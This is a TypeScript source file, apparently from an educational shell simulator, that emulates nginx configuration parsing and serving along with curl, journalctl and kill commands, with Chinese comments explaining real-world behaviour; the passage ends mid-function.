function deployConfigFiles(state: ShellState): string[] {
  const root = state.linuxFs!;
  const files: string[] = [];
  const confD = getNode(root, "/etc/nginx/conf.d");
  if (confD?.children) {
    for (const [name, node] of confD.children) if (name.endsWith(".conf") && node.type === "file") files.push(`/etc/nginx/conf.d/${name}`);
  }
  // 只扫 sites-enabled：nginx.conf 里 include 的就是它，sites-available 只是一份「备着不用」的库。
  // 把 sites-available 也读进来会出现现实中不存在的「重复 listen 80」——默认站点明明已经摘掉了
  const dir = getNode(root, "/etc/nginx/sites-enabled");
  if (dir?.children) {
    for (const [name, node] of dir.children) {
      let target = node;
      let path = `/etc/nginx/sites-enabled/${name}`;
      // sites-enabled 里通常是指向 sites-available 的软链：读真身
      if (target.type === "symlink" && target.target) {
        const resolved = target.target.startsWith("/") ? target.target : `/etc/nginx/sites-enabled/${target.target}`;
        const real = getNode(root, resolved);
        if (real) { target = real; path = resolved; }
      }
      if (target.type === "file") files.push(path);
    }
  }
  return [...new Set(files)];
}

/** 逐行读 nginx 配置：只认 listen / server_name / root / index / try_files / location / proxy_pass / alias */
function parseNginxFiles(state: ShellState): NginxParse {
  const root = state.linuxFs!;
  const result: NginxParse = { servers: [], errors: [], files: [] };
  for (const file of deployConfigFiles(state)) {
    const node = getNode(root, file);
    if (!node || node.type !== "file" || !node.content) continue;
    result.files.push(file);
    const lines = node.content.split("\n");
    let server: NginxServer | null = null;
    let location: NginxLocation | null = null;
    let depth = 0;
    for (let i = 0; i < lines.length; i++) {
      const raw = lines[i];
      const line = raw.split("#")[0].trim();
      if (!line) continue;
      const lineNo = i + 1;
      if (line === "}") {
        depth -= 1;
        if (location) { if (location.prefix !== "__pending") server?.locations.push(location); location = null; }
        else if (server) { result.servers.push(server); server = null; }
        continue;
      }
      if (line.endsWith("{")) {
        depth += 1;
        const head = line.slice(0, -1).trim();
        if (/^server\b/.test(head)) {
          if (server) result.errors.push(`${file}:${lineNo}: unexpected "{": a server block is already open`);
          server = { file, line: lineNo, listen: 80, serverName: "_", locations: [] };
        } else if (head.startsWith("location")) {
          if (!server) result.errors.push(`${file}:${lineNo}: "location" directive is not allowed here`);
          location = { prefix: "__pending" };
          const m = /^location\s+(?:[=~^*]+\s+)?(\S+)/.exec(head);
          if (!m) {
            result.errors.push(`${file}:${lineNo}: invalid location modifier`);
          } else {
            location.prefix = m[1];
          }
        }
        continue;
      }
      if (!line.endsWith(";")) {
        result.errors.push(`${file}:${lineNo}: directive "${line.split(/\s+/)[0]}" is not terminated by ";"`);
        continue;
      }
      const body = line.slice(0, -1).trim();
      const sp = body.search(/\s/);
      const key = sp < 0 ? body : body.slice(0, sp);
      const value = sp < 0 ? "" : body.slice(sp + 1).trim().replace(/^["']|["']$/g, "");
      if (key === "listen" && server) {
        const port = Number(/(\d+)/.exec(value)?.[1]);
        if (!port) result.errors.push(`${file}:${lineNo}: invalid port in "listen ${value}"`);
        else server.listen = port;
      } else if (key === "server_name" && server) {
        server.serverName = value.split(/\s+/)[0] || "_";
      } else if (key === "root") {
        if (location) location.root = value; else if (server) server.root = value;
      } else if (key === "index") {
        if (location) location.index = value.split(/\s+/)[0]; else if (server) server.index = value.split(/\s+/)[0];
      } else if (key === "try_files") {
        if (location) location.tryFiles = value; else if (server) server.tryFiles = value;
      } else if (key === "alias" && location) {
        location.alias = value;
      } else if (key === "proxy_pass") {
        const m = /^https?:\/\/([^/:\s]+)(?::(\d+))?(\/.*)?$/.exec(value);
        if (!m) {
          result.errors.push(`${file}:${lineNo}: invalid URL prefix in "proxy_pass ${value}"`);
        } else if (location) {
          location.proxyPass = { host: m[1], port: m[2] ? Number(m[2]) : 80 };
        }
      }
    }
    if (server) result.errors.push(`${file}: unexpected end of file, expecting "}"`);
    else if (depth > 0) result.errors.push(`${file}: unexpected end of file, expecting "}"`);
  }
  // 同一个端口被两份配置抢：真 nginx 起不来
  const seen: Record<number, string> = {};
  for (const s of result.servers) {
    if (seen[s.listen]) result.errors.push(`${s.file}:${s.line}: a duplicate listen 0.0.0.0:${s.listen} (already in ${seen[s.listen]})`);
    else seen[s.listen] = s.file;
  }
  return result;
}

/** 把解析结果摊平成「一条 location 一项」的运行表（HTTP 判定直接查它） */
function deploySiteTable(parse: NginxParse): DeploySite[] {
  const sites: DeploySite[] = [];
  for (const s of parse.servers) {
    if (!s.locations.length) {
      sites.push({ file: s.file, listen: s.listen, serverName: s.serverName, root: s.root, tryFiles: s.tryFiles, location: "/" });
      continue;
    }
    for (const l of s.locations) {
      if (l.prefix === "__pending") continue;
      sites.push({
        file: s.file,
        listen: s.listen,
        serverName: s.serverName,
        root: l.root ?? s.root,
        alias: l.alias,
        tryFiles: l.tryFiles ?? s.tryFiles,
        proxyPass: l.proxyPass,
        location: l.prefix,
      });
    }
  }
  return sites;
}

function deployNginxReload(state: ShellState): { lines: ShellLine[]; ok: boolean; errors: string[] } {
  const parse = parseNginxFiles(state);
  if (parse.errors.length) {
    state.deployNginxTest = { ok: false, at: deployStamp() };
    return {
      ok: false,
      errors: parse.errors,
      lines: parse.errors.map((e) => err(`nginx: [emerg] ${e.split(": ").slice(1).join(": ")} in ${e.split(": ")[0]}:${e.split(":")[1]}`)),
    };
  }
  state.deploySites = deploySiteTable(parse);
  state.deployNginxTest = { ok: true, at: deployStamp() };
  return { ok: true, lines: [], errors: [] };
}

/** nginx 起停：监听端口跟着配置里的 listen 走 */
function deployNginxListenPorts(state: ShellState): number[] {
  const ports = new Set<number>();
  for (const s of state.deploySites || []) ports.add(s.listen);
  if (!ports.size) ports.add(80);
  return [...ports];
}

function deployNginxStart(state: ShellState): ShellLine[] {
  const root = state.linuxFs!;
  if (!getNode(root, "/etc/nginx/nginx.conf")) {
    return [err("nginx: [emerg] open() \"/etc/nginx/nginx.conf\" failed (2: No such file or directory)")];
  }
  const enabled = deployNginxListenPorts(state);
  for (const port of enabled) {
    const taken = (state.listeners || []).find((l) => l.port === port && l.process !== "nginx");
    if (taken) {
      state.services = { ...state.services, nginx: "Stopped" };
      return [err(`nginx: [emerg] bind() to 0.0.0.0:${port} failed (98: Address already in use)`)];
    }
  }
  state.services = { ...state.services, nginx: "Running" };
  state.listeners = [
    ...(state.listeners || []).filter((l) => l.process !== "nginx"),
    ...enabled.map((port) => ({ proto: "tcp" as const, bind: "0.0.0.0", port, process: "nginx", pid: 1001, fd: 6 })),
  ];
  return [];
}

function deployNginxStop(state: ShellState): ShellLine[] {
  state.services = { ...state.services, nginx: "Stopped" };
  state.listeners = (state.listeners || []).filter((l) => l.process !== "nginx");
  return [];
}

/* ─── HTTP 链路：curl 到底看到了什么 ──────────────────────────── */

type DeployResponse =
  | { refused: true; port: number }
  | {
    status: number;
    contentType: string;
    body: string;
    server: string;
    file?: string;
    upstream?: { host: string; port: number };
  };

const DEPLOY_STATUS_TEXT: Record<number, string> = {
  200: "OK", 204: "No Content", 301: "Moved Permanently", 302: "Found",
  304: "Not Modified", 403: "Forbidden", 404: "Not Found", 405: "Not Method Allowed",
  500: "Internal Server Error", 502: "Bad Gateway", 503: "Service Unavailable",
};

function deployContentType(path: string): string {
  if (path.endsWith(".html")) return "text/html";
  if (path.endsWith(".js") || path.endsWith(".mjs")) return "application/javascript";
  if (path.endsWith(".css")) return "text/css";
  if (path.endsWith(".json")) return "application/json";
  if (path.endsWith(".svg")) return "image/svg+xml";
  if (path.endsWith(".png")) return "image/png";
  if (path.endsWith(".ico")) return "image/x-icon";
  if (path.endsWith(".txt")) return "text/plain";
  return "text/plain";
}

function deployMissingHtml(title: string, text: string): string {
  return `<html>\r\n<head><title>${title}</title></head>\r\n<body>\r\n<center><h1>${title}</h1></center>\r\n<hr><center>${text}</center>\r\n</body>\r\n</html>\r\n`;
}

/** 应用自己的回答：健康检查 200、已知路由 200、其余按各自框架的 404 说话 */
function deployAppRespond(state: ShellState, app: DeployApp, urlPath: string): DeployResponse {
  const clean = urlPath.split("?")[0] || "/";
  // 静态资源是真从应用目录里找的（Next/Nuxt 的产物就摆在那儿）—— 忘了拷 .next/static
  // 就是真的找不到文件，页面一片白：404 不是装出来的
  if (app.lang === "node" && clean.includes(".")) {
    const node = getNode(state.linuxFs!, resolvePath(app.dir, clean.replace(/^\//, ""), deployHomeOf(state)), deployHomeOf(state));
    if (node && node.type === "file") {
      return { status: 200, contentType: deployContentType(clean), body: node.content || "", server: "", file: resolvePath(app.dir, clean.replace(/^\//, ""), deployHomeOf(state)) };
    }
  }
  const known = [app.health, ...(app.routes || [])].filter(Boolean) as string[];
  const hit = known.find((r) => r === clean || (r.endsWith("/") && clean.startsWith(r)) || clean.startsWith(r + "/"));
  if (hit) {
    const isJson = (app.health && hit === app.health) || /^\/api/.test(hit) || hit.endsWith("/api");
    const body = app.health && hit === app.health
      ? (app.healthBody || '{"status":"UP"}')
      : isJson
        ? `{"ok":true,"path":"${clean}"}`
        : "<!DOCTYPE html><html><head><title>Ops Lab</title></head><body><div id=\"app\">Ops Lab</div></body></html>";
    return { status: 200, contentType: isJson ? "application/json" : "text/html", body, server: app.lang === "java" ? "Apache-Coyote/1.1" : "uvicorn" };
  }
  if (app.lang === "java") {
    return { status: 404, contentType: "application/json", server: "Apache-Coyote/1.1", body: `{"timestamp":"${new Date().toISOString()}","status":404,"error":"Not Found","path":"${clean}"}` };
  }
  if (app.lang === "go") return { status: 404, contentType: "text/plain", server: "", body: "404 page not found" };
  if (app.lang === "python") return { status: 404, contentType: "application/json", server: "uvicorn", body: '{"detail":"Not Found"}' };
  return { status: 404, contentType: "text/html", server: "", body: "<!DOCTYPE html><html><head><title>404: This page could not be found.</title></head><body><div style=\"font-family:system-ui;text-align:center\"><h1>404</h1><h2>This page could not be found.</h2></div></body></html>" };
}

/** 静态文件：root / alias / try_files 都在真文件树上找，找不到就是找不到 */
function deployStaticTarget(state: ShellState, site: DeploySite, urlPath: string): string | undefined {
  const clean = urlPath.split("?")[0] || "/";
  let target: string | undefined;
  if (site.alias) {
    // nginx 剥掉的是 location 里写的那串前缀本身（含结尾斜杠），然后把 alias 原样拼上去。
    // 所以 `location /admin/ { alias /var/www/admin; }`（alias 少了结尾斜杠）遇到
    // /admin/favicon.ico 会拼成 /var/www/adminfavicon.ico —— 404 就是这么来的，
    // 这个误差是这一关的教学重点，不替学生圆回来
    const rest = clean.startsWith(site.location) ? clean.slice(site.location.length) : clean;
    target = (site.alias + rest).replace(/\/{2,}/g, "/");
  } else if (site.root) {
    target = site.root.replace(/\/+$/, "") + clean;
  }
  if (!target) return undefined;
  if (clean.endsWith("/") && !target.endsWith("/")) target += "/";
  return target;
}

function deployServeStatic(state: ShellState, site: DeploySite, urlPath: string, depth = 0): DeployResponse {
  const root = state.linuxFs!;
  const home = deployHomeOf(state);
  const server = "nginx/1.24.0 (Ubuntu)";
  const guess = deployStaticTarget(state, site, urlPath);
  const candidates: string[] = [];
  if (guess) candidates.push(guess);
  const index = "index.html";
  for (const c of [...candidates]) if (!/\.\w+$/.test(c)) candidates.push(`${c.replace(/\/$/, "")}/${index}`);
  let node: FsNode | null = null;
  let hitPath = "";
  for (const c of candidates) {
    const found = getNode(root, c, home);
    if (!found) continue;
    if (found.type === "dir") continue;
    if (found.type === "symlink" && found.target) continue;
    node = found; hitPath = c; break;
  }
  // try_files 兜底：最后一个参数以 / 开头就是「都找不到时交给这个 URI」
  if (!node && site.tryFiles) {
    const last = site.tryFiles.split(/\s+/).filter(Boolean).pop() || "";
    if (last.startsWith("/") && depth < 3) {
      const fallbackSite: DeploySite = { ...site, tryFiles: undefined };
      const fbGuess = deployStaticTarget(state, fallbackSite, last);
      const fbNode = fbGuess ? getNode(root, fbGuess, home) : null;
      if (fbNode && fbNode.type === "file") {
        return { status: 200, contentType: deployContentType(fbGuess!), body: fbNode.content || "", server, file: fbGuess! };
      }
    }
    return { status: 404, contentType: "text/html", server, body: deployMissingHtml("404 Not Found", "nginx/1.24.0 (Ubuntu)") };
  }
  if (!node) {
    return { status: 404, contentType: "text/html", server, body: deployMissingHtml("404 Not Found", "nginx/1.24.0 (Ubuntu)") };
  }
  return { status: 200, contentType: deployContentType(hitPath), body: node.content || "", server, file: hitPath };
}

function serverNameOf(state: ShellState): string {
  return state.env?.HOSTNAME || DEPLOY_HOSTNAME;
}

/** 一次请求的完整链路：端口 → 谁在听 → 应用 / nginx → 静态文件或代理 */
function deployRequest(state: ShellState, port: number, urlPath: string, host: string, depth = 0): DeployResponse {
  const listeners = state.listeners || [];
  const listener = listeners.find((l) => l.port === port);
  if (!listener) return { refused: true, port };
  if (listener.process === "nginx") {
    const sites = (state.deploySites || []).filter((s) => s.listen === port);
    if (!sites.length) {
      return { status: 404, contentType: "text/html", server: "nginx/1.24.0 (Ubuntu)", body: deployMissingHtml("404 Not Found", "nginx/1.24.0 (Ubuntu)") };
    }
    const named = sites.filter((s) => s.serverName === host || s.serverName === "_" || s.serverName === serverNameOf(state));
    const pool = named.length ? named : sites;
    const match = [...pool].sort((a, b) => b.location.length - a.location.length).find((s) => urlPath.startsWith(s.location.replace(/\/$/, "")) || urlPath.startsWith(s.location));
    const site = match || pool[0];
    if (site.proxyPass) {
      const upstream = deployRequest(state, site.proxyPass.port, urlPath, "127.0.0.1", depth + 1);
      if ("refused" in upstream) {
        deployLogError(state, `connect() failed (111: Connection refused) while connecting to upstream, client: 10.0.0.7, server: ${site.serverName}, request: "GET ${urlPath} HTTP/1.1", upstream: "http://127.0.0.1:${site.proxyPass.port}${urlPath}", host: "${host}"`);
        return { status: 502, contentType: "text/html", server: "nginx/1.24.0 (Ubuntu)", upstream: site.proxyPass, body: deployMissingHtml("502 Bad Gateway", "nginx/1.24.0 (Ubuntu)") };
      }
      return { ...upstream, server: "nginx/1.24.0 (Ubuntu)", upstream: site.proxyPass };
    }
    return deployServeStatic(state, site, urlPath);
  }
  // docker run -p 8080:3000 映射出来的端口：真机上在听它的是 docker-proxy，转发进容器
  if (listener.process === "docker-proxy") {
    const hit = Object.entries(state.containers || {}).find(([, c]) => c.status === "running" && c.ports
      && Number(c.ports.split(":")[0]) === port);
    if (!hit) return { refused: true, port };
    const [cname, container] = hit;
    return {
      status: 200,
      contentType: "text/html",
      server: "nginx/1.24.0 (Ubuntu)",
      body: `<!DOCTYPE html>\n<html>\n<head><title>${cname}</title></head>\n<body>\n<h1>It works!</h1>\n<p>Container "${cname}" (image ${container.image}) answered this request through the docker-proxy.</p>\n</body>\n</html>`,
    };
  }
  const app = Object.values(state.deployApps || {}).find((a) => a.status === "Running" && a.port === port);
  if (app) return deployAppRespond(state, app, urlPath);
  return { refused: true, port };
}

/** nginx 的 error.log 是真文件：502 是会写进去的 */
function deployLogError(state: ShellState, text: string) {
  const root = state.linuxFs!;
  const home = deployHomeOf(state);
  const path = "/var/log/nginx/error.log";
  const now = new Date();
  const p = (n: number) => String(n).padStart(2, "0");
  const line = `${now.getFullYear()}/${p(now.getMonth() + 1)}/${p(now.getDate())} ${p(now.getHours())}:${p(now.getMinutes())}:${p(now.getSeconds())} [error] 1002#1002: *7 ${text}`;
  const node = getNode(root, path, home);
  if (node && node.type === "file") {
    node.content = (node.content ? node.content.replace(/\n*$/, "\n") : "") + line + "\n";
    node.size = node.content.length;
    node.modified = new Date();
  } else {
    makeDirs(root, "/var/log/nginx", "root", "root", 0o755);
    makeFile(root, path, line + "\n", "www-data", "www-data", 0o644);
  }
}

/* ─── 参数解析：和 Linux 引擎同一套规矩（去引号 + $VAR/~ 展开） ─── */

function deployParse(state: ShellState, actual: string): { cmd: string; args: string[] } {
  const [cmd0, ...rawArgs] = actual.split(/\s+/);
  const vars = state.env || DEFAULT_ENV;
  const home = deployHomeOf(state);
  return { cmd: cmd0, args: rawArgs.map((a) => expandVars(a.replace(/^['"]|['"]$/g, ""), vars, home)) };
}

function deployStripSudo(command: string): { cmd: string; isRoot: boolean } {
  let actual = command;
  let target: string | null = null;
  if (actual.startsWith("sudo ")) {
    const rest = actual.slice(5).trim();
    if (rest.startsWith("-u ")) {
      const parts = rest.slice(3).trim().split(/\s+/);
      target = parts[0];
      actual = parts.slice(1).join(" ");
    } else if (!rest.startsWith("-l") && !rest.startsWith("--list")) {
      target = "root";
      actual = rest;
    }
  }
  return { cmd: actual, isRoot: target === "root" };
}

/* ─── nginx ───────────────────────────────────────────────────── */

function runNginx(state: ShellState, actual: string, isRoot: boolean): CommandResult {
  const { args } = deployParse(state, actual);
  const testOnly = args.includes("-t");
  const dump = args.includes("-T");
  const signalIdx = args.indexOf("-s");
  const signal = signalIdx >= 0 ? args[signalIdx + 1] : null;

  const dumpConfig = (): ShellLine[] => {
    const lines: ShellLine[] = [];
    const root = state.linuxFs!;
    const home = deployHomeOf(state);
    for (const file of ["/etc/nginx/nginx.conf", ...deployConfigFiles(state)]) {
      const node = getNode(root, file, home);
      if (!node || node.type !== "file") continue;
      lines.push({ text: `# configuration file ${file}:` });
      for (const l of (node.content || "").split("\n")) lines.push({ text: l });
      lines.push({ text: "" });
    }
    return lines;
  };

  if (signal === "reload") {
    if (!isRoot) return result(state, [err("nginx: [error] open() \"/run/nginx.pid\" failed (13: Permission denied)")], "reload 需要 root（nginx 是 root 起的）", "permissions", "error");
    if (state.services?.nginx !== "Running") {
      return result(state, [err("nginx: [error] open() \"/run/nginx.pid\" failed (2: No such file or directory)")], "nginx 没在跑，没什么可 reload 的", "services", "error");
    }
    const reload = deployNginxReload(state);
    if (!reload.ok) {
      // 配置错了：master 会把错打出来，但继续用旧配置服务（老站点一个都没掉）
      return result(state, [...reload.lines, err("nginx: [emerg] reload failed, still serving the old configuration")], "配置有错：reload 被拒，线上还是旧配置", "services", "error");
    }
    applyNginxListeners(state);
    return result(state, [], "按新配置热加载了 nginx（老连接不断）", "services", "nginx-reload");
  }
  if (signal === "stop" || signal === "quit") {
    if (!isRoot) return result(state, [err("nginx: [error] open() \"/run/nginx.pid\" failed (13: Permission denied)")], "需要 root", "permissions", "error");
    if (state.services?.nginx !== "Running") return result(state, [], "nginx 本来就没在跑", "services", "nginx-stop");
    deployNginxStop(state);
    return result(state, [], "停掉了 nginx", "services", "nginx-stop");
  }

  // 不带 -s：先校验配置，再决定起不起得动（真 nginx 就是这个顺序）
  const parse = parseNginxFiles(state);
  if (parse.errors.length) {
    state.deployNginxTest = { ok: false, at: deployStamp() };
    const lines = parse.errors.map((e) => {
      const [file, line, ...rest] = e.split(":");
      return err(`nginx: [emerg] ${rest.join(":").trim()} in ${file}:${line}`);
    });
    return result(state, [...lines, err("nginx: configuration file /etc/nginx/nginx.conf test failed")], "配置语法有错，nginx 起不来", "services", "error");
  }
  if (testOnly || dump) {
    state.deployNginxTest = { ok: true, at: deployStamp() };
    state.deploySites = deploySiteTable(parse);
    const head: ShellLine[] = [{ text: "nginx: the configuration file /etc/nginx/nginx.conf syntax is ok" }];
    if (dump) head.push(...dumpConfig());
    return result(state, [...head, ok("nginx: configuration file /etc/nginx/nginx.conf test is successful")], "校验了 nginx 配置：语法没问题", "services", "nginx-test");
  }
  if (!isRoot) return result(state, [err("nginx: [emerg] bind() to 0.0.0.0:80 failed (13: Permission denied)")], "80 只能 root 起，前面加 sudo", "permissions", "error");
  if (state.services?.nginx === "Running") {
    return result(state, [err("nginx: [emerg] bind() to 0.0.0.0:80 failed (98: Address already in use)")], "nginx 已经在跑了", "services", "error");
  }
  state.deploySites = deploySiteTable(parse);
  state.deployNginxTest = { ok: true, at: deployStamp() };
  const started = deployNginxStart(state);
  if (started.length) return result(state, started, "nginx 起不来", "services", "error");
  return result(state, [], "启动了 nginx（真机成功时静默）", "services", "nginx-start");
}

function applyNginxListeners(state: ShellState) {
  if (state.services?.nginx !== "Running") return;
  const ports = deployNginxListenPorts(state);
  state.listeners = [
    ...(state.listeners || []).filter((l) => l.process !== "nginx"),
    ...ports.map((port) => ({ proto: "tcp" as const, bind: "0.0.0.0", port, process: "nginx", pid: 1001, fd: 6 })),
  ];
}

/* ─── curl ────────────────────────────────────────────────────── */

function deployParseUrl(raw: string, defaultPort = 80): { host: string; port: number; path: string } | null {
  let rest = raw;
  let port = defaultPort;
  const scheme = /^(https?):\/\//.exec(rest);
  if (scheme) {
    port = scheme[1] === "https" ? 443 : 80;
    rest = rest.slice(scheme[0].length);
  }
  const slash = rest.indexOf("/");
  const authority = slash < 0 ? rest : rest.slice(0, slash);
  const path = slash < 0 ? "/" : rest.slice(slash);
  if (!authority) return null;
  const colon = authority.lastIndexOf(":");
  let host = authority;
  if (colon >= 0) {
    host = authority.slice(0, colon);
    port = Number(authority.slice(colon + 1));
  }
  return { host, port, path: path || "/" };
}

function runCurl(state: ShellState, actual: string): CommandResult {
  const { args } = deployParse(state, actual);
  let silent = false;
  let verbose = false;
  let headOnly = false;
  let withHeaders = false;
  let failOnError = false;
  let output: string | null = null;
  let writeOut: string | null = null;
  let url = "";
  for (let i = 0; i < args.length; i++) {
    const a = args[i];
    if (a === "-s" || a === "--silent") silent = true;
    else if (a === "-S" || a === "--show-error") continue;
    else if (a === "-v" || a === "--verbose") verbose = true;
    else if (a === "-I" || a === "--head") { headOnly = true; withHeaders = true; }
    else if (a === "-i" || a === "--include") withHeaders = true;
    else if (a === "-f" || a === "--fail") failOnError = true;
    else if (a === "-L" || a === "--location" || a === "-k" || a === "--insecure") continue;
    else if (a === "-o" || a === "--output") { output = args[++i] || ""; }
    else if (a.startsWith("--output=")) output = a.slice(9);
    else if (a === "-w" || a === "--write-out") writeOut = args[++i] || "";
    else if (a.startsWith("--write-out=")) writeOut = a.slice(12);
    else if (a === "-X" || a === "--request") { i++; }
    else if (a === "-H" || a === "--header" || a === "-d" || a === "--data" || a === "-u" || a === "-m" || a === "--max-time" || a === "--connect-timeout") { i++; }
    else if (a.startsWith("-") && a.length > 1) continue;
    else url = a;
  }
  if (!url) return result(state, [err("curl: no URL specified!"), { text: "curl: try 'curl --help' for more information" }], "curl 后面要跟地址", "terminal", "error");
  const parsed = deployParseUrl(url);
  if (!parsed) return result(state, [err(`curl: (3) URL rejected: Malformed input to a URL function`)], "地址没写对", "terminal", "error");
  const { host, port, path } = parsed;

  const res = deployRequest(state, port, path, host);
  if ("refused" in res) {
    return result(state, [
      err(`curl: (7) Failed to connect to ${host} port ${port} after 0 ms: Couldn't connect to server`),
    ], `连不上 ${host}:${port}（这个端口上没人在听）`, "network", "error");
  }

  const lines: ShellLine[] = [];
  const statusText = DEPLOY_STATUS_TEXT[res.status] || "OK";
  const headerLines = [
    `HTTP/1.1 ${res.status} ${statusText}`,
    `Server: ${res.server}`,
    `Date: ${new Date().toUTCString()}`,
    `Content-Type: ${res.contentType}${res.contentType === "text/html" ? "; charset=utf-8" : ""}`,
    `Content-Length: ${byteLength(res.body)}`,
    "Connection: keep-alive",
  ];

  if (verbose) {
    lines.push({ text: `*   Trying 127.0.0.1:${port}...`, tone: "info" });
    lines.push({ text: `* Connected to ${host} (127.0.0.1) port ${port} (#0)`, tone: "info" });
    lines.push({ text: `> GET ${path} HTTP/1.1`, tone: "info" });
    lines.push({ text: `> Host: ${host}`, tone: "info" });
    lines.push({ text: "> User-Agent: curl/7.81.0", tone: "info" });
    lines.push({ text: "> Accept: */*", tone: "info" });
    lines.push({ text: ">", tone: "info" });
  }
  if (!silent && !verbose && !headOnly) {
    lines.push({ text: "  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current" });
    lines.push({ text: "                                 Dload  Upload   Total   Spent    Left  Speed" });
    lines.push({ text: `${String(byteLength(res.body)).padStart(3)} ${String(byteLength(res.body)).padStart(8)}  100 ${String(byteLength(res.body)).padStart(8)}    0     0   ${String(byteLength(res.body) * 4).padStart(6)}      0 --:--:-- --:--:-- --:--:-- ${String(byteLength(res.body) * 4).padStart(6)}` });
  }
  const tone = res.status >= 400 ? "alert" : "normal";
  if (withHeaders) for (const h of headerLines) lines.push({ text: h, tone });
  if (failOnError && res.status >= 400 && !headOnly) {
    lines.push(err(`curl: (22) The requested URL returned error: ${res.status}`));
    return result(state, lines, `请求失败：服务器返回 ${res.status}`, "network", "error");
  }
  if (!headOnly && !(failOnError && res.status >= 400)) {
    if (output && output !== "/dev/null") {
      const root = state.linuxFs!;
      const target = resolvePath(state.cwd, output, deployHomeOf(state));
      const parent = getParentNode(root, target);
      if (!parent) lines.push(err(`Warning: Failed to create the file ${output}: No such file or directory`));
      else {
        makeFile(root, target, res.body, getLinuxUser(state).name, getLinuxUser(state).groups[0] || "deploy", 0o644);
        if (!silent) lines.push(ok(`  % Saved to '${output}'`));
      }
    } else if (output !== "/dev/null") {
      for (const l of res.body.split("\n")) lines.push({ text: l, tone });
    }
  }
  if (writeOut) {
    const text = writeOut.replace(/\\n/g, "\n").replace(/\{http_code\}/g, String(res.status)).replace(/\{size_download\}/g, String(byteLength(res.body))).replace(/\{content_type\}/g, res.contentType);
    lines.push({ text: text.replace(/\n$/, ""), tone });
  }
  return result(state, lines, `访问了 http://${host}:${port}${path} → ${res.status} ${statusText}`, "network", "curl");
}

/* ─── journalctl ──────────────────────────────────────────────── */

function deployJournalLines(state: ShellState, app: DeployApp, count: number | null, onlyErrors: boolean): string[] {
  const root = state.linuxFs!;
  const node = getNode(root, resolvePath("/", app.logFile || `/var/log/apps/${deployUnitKey(app.unit)}.log`, deployHomeOf(state)));
  const raw = node && node.type === "file" ? node.content || "" : "";
  let lines = raw.split("\n").filter(Boolean);
  if (onlyErrors) lines = lines.filter((l) => /error|fail|exception|refused|required/i.test(l));
  if (count !== null) lines = lines.slice(-count);
  const stamp = deployJournalStamp();
  return lines.map((l) => `${stamp} ${serverNameOf(state)} ${deployProcessName(app)}[${app.pid || 0}]: ${l}`);
}

function runJournalctl(state: ShellState, actual: string): CommandResult {
  const { args } = deployParse(state, actual);
  const unitIdx = args.indexOf("-u");
  const unitArg = unitIdx >= 0 ? args[unitIdx + 1] : (args.find((a) => !a.startsWith("-") && a !== "-n" && a !== "-p" && a !== "-xe" && a !== "err") || null);
  const nIdx = args.findIndex((a) => a === "-n" || /^-n\d+$/.test(a));
  let count: number | null = null;
  if (nIdx >= 0) {
    const token = args[nIdx];
    count = token === "-n" ? Number(args[nIdx + 1] || 10) : Number(token.slice(2));
  }
  const onlyErrors = args.includes("-p") || args.includes("-xe");
  const follow = args.includes("-f");
  const lines: ShellLine[] = [];

  if (!unitArg) {
    lines.push({ text: "-- Logs begin at Sat 2026-09-12 08:00:12 CST, end at " + deployStamp() + " CST. --", tone: "info" });
    for (const app of Object.values(state.deployApps || {})) {
      for (const l of deployJournalLines(state, app, count, onlyErrors)) lines.push({ text: l });
    }
    return result(state, lines, "翻了系统日志（-u 指定单元才看得清是哪个服务）", "logs", "journalctl");
  }
  const name = deployUnitKey(unitArg);
  if (name === "nginx") {
    const root = state.linuxFs!;
    const node = getNode(root, "/var/log/nginx/error.log", deployHomeOf(state));
    if (!node || !node.content) {
      lines.push({ text: `-- No entries for nginx --`, tone: "info" });
      return result(state, lines, "nginx 的日志里还没有东西", "logs", "journalctl");
    }
    for (const l of (node.content || "").split("\n").filter(Boolean)) lines.push({ text: l, tone: /\[error\]/.test(l) ? "alert" : "normal" });
    return result(state, lines, "看了 nginx 的错误日志", "logs", "journalctl");
  }
  const app = findDeployApp(state, name);
  if (!app) {
    lines.push({ text: `-- No entries --`, tone: "info" });
    return result(state, lines, `这台机器上没有 ${name} 这个单元的日志`, "logs", "journalctl");
  }
  const entries = deployJournalLines(state, app, count, onlyErrors);
  if (!entries.length) lines.push({ text: "-- No entries --", tone: "info" });
  else for (const l of entries) lines.push({ text: l, tone: /error|fail|exception|refused|required/i.test(l) ? "alert" : "normal" });
  if (follow) lines.push({ text: "-- following journal, Ctrl+C to stop --", tone: "warn" });
  return result(state, lines, `看了 ${name} 的日志`, "logs", "journalctl");
}

/* ─── kill / pkill ────────────────────────────────────────────── */

function runKill(state: ShellState, actual: string, isRoot: boolean): CommandResult {
  const { args } = deployParse(state, actual);
  const signalArg = args.find((a) => /^-(\d+|SIG[A-Z]+|[A-Z]+)$/.test(a));
  const rawSignal = signalArg ? signalArg.slice(1) : "TERM";
  const signal = rawSignal === "9" ? "SIGKILL" : rawSignal.startsWith("SIG") ? rawSignal : `SIG${rawSignal}`;
  const pids = args.filter((a) => /^\d+$/.test(a)).map(Number);
  if (!pids.length) return result(state, [err("kill: usage: kill [-s sigspec | -n signum | -sigspec] pid | jobspec ... or kill -l [sigspec]")], "kill 后面要跟进程号", "terminal", "error");
  const lines: ShellLine[] = [];
  let killed = 0;
  for (const pid of pids) {
    const app = Object.values(state.deployApps || {}).find((a) => a.pid === pid);
    if (app) {
      deployStopApp(state, app, signal);
      killed++;
      continue;
    }
    // 没有归属应用的裸进程：上周 nohup 起的老版本还占着端口，谁都不管它 —— 也得能杀
    const orphan = (state.listeners || []).find((l) => l.pid === pid);
    if (orphan) {
      state.listeners = (state.listeners || []).filter((l) => l.pid !== pid);
      killed++;
      continue;
    }
    if (pid === 1001 && state.services?.nginx === "Running") {
      // nginx 是 root 起的：普通用户连 kill 都发不出去（真机就是这个 errno）
      if (!isRoot) { lines.push(err(`bash: kill: (${pid}) - Operation not permitted`)); continue; }
      deployNginxStop(state);
      killed++;
      continue;
    }
    lines.push(err(`bash: kill: (${pid}) - No such process`));
  }
  if (lines.length) return result(state, lines, "有进程号不存在或者没权限", "processes", "error");
  return result(state, [], `给 ${killed} 个进程发了 ${signal}`, "processes", "kill");
}

function runPkill(state: ShellState, actual: string, isRoot: boolean): CommandResult {
  const { args } = deployParse(state, actual);
  const full = args.includes("-f") || args.includes("-ef");
  const pattern = args.filter((a) => !a.startsWith("-")).pop() || "";
  if (!pattern) return result(state, [err("pkill: no process name specified")], "pkill 后面要跟匹配串", "terminal", "error");
  const hay = pattern.toLowerCase();
  if ("nginx".includes(hay) && hay.length > 2) {
